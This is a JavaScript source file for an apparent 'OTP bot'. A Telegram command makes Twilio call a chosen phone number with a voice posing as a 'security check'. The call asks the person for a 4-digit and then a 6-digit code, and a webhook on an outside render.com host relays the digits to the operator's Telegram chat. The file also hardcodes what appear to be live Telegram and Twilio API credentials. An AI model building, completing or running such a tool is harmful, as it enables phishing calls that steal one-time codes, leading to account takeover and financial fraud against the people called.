const TelegramBot = require('node-telegram-bot-api');
const twilio = require('twilio');
const express = require('express');

const MY_NUMBER = '+18882694120';
const bot = new TelegramBot('9001842380:AAFyDRGCHQoWYKLXP0qKr8ff9mTfTNFue7c', {
  polling: true,
  request: { agentOptions: { family: 4 } }
});

const client = twilio('AC4026bcb64713e8b0ce82e0f1ed799ebe', 'f38cdf39ad80d8daa0031a11f7d04907');
const app = express();
app.use(express.urlencoded({ extended: false }));

let callRequests = {};

function decodeKeypad(input) {
  const map = {
    '2':'abc','3':'def','4':'ghi','5':'jkl',
    '6':'mno','7':'pqrs','8':'tuv','9':'wxyz','0':' '
  };
  return input.split(' ').map(code => {
    if (!code) return '';
    const key = code[0];
    const idx = code.length - 1;
    return map[key] ? map[key][idx] : '';
  }).join('');
}

bot.on('message', (msg) => {
  callRequests[msg.chat.id] = msg.chat.id;
});

bot.onText(/\/start/, (msg) => {
  bot.sendMessage(msg.chat.id, 'Use /call +15551234567');
});

bot.onText(/\/call (\+[\d]+)/, (msg, match) => {
  const number = match[1];
  callRequests[number] = msg.chat.id;

  client.calls.create({
    from: MY_NUMBER,
    to: number,
    twiml: `<Response>
      <Say>Hi, this is a security check.</Say>
      <Say>Please enter your 4 digit code.</Say>
      <Gather numDigits="4" finishOnKey="#"
        action="https://otp-bot-gkti.onrender.com/webhook?step=1" method="POST">
      </Gather>
      <Say>Thank you, goodbye.</Say>
    </Response>`
  });

  bot.sendMessage(msg.chat.id, 'Calling ' + number + '...');
});

app.post('/webhook', (req, res) => {
  const digits = req.body.Digits || 'No input';
  const to = req.body.To;
  const step = req.query.step;
  const chatId = callRequests[to];

  if (chatId) {
    const decoded = decodeKeypad(digits);
    if (step === '1') {
      bot.sendMessage(chatId, 'Code 1: ' + digits + ' ("' + decoded + '")');
    } else if (step === '2') {
      bot.sendMessage(chatId, 'Code 2: ' + digits + ' ("' + decoded + '")');
    }
  }

  res.type('text/xml');
  if (step === '1') {
    res.send(`<Response>
      <Say>Now enter your 6 digit code.</Say>
      <Gather numDigits="6" finishOnKey="#"
        action="https://otp-bot-gkti.onrender.com/webhook?step=2" method="POST">
      </Gather>
      <Say>Thank you, goodbye.</Say>
    </Response>`);
  } else {
    res.send('<Response><Say>Thank you, goodbye.</Say></Response>');
  }
});

app.get('/', (req, res) => {
  res.send('Bot is running');
});

app.listen(process.env.PORT || 3000);
console.log('Bot is running...');
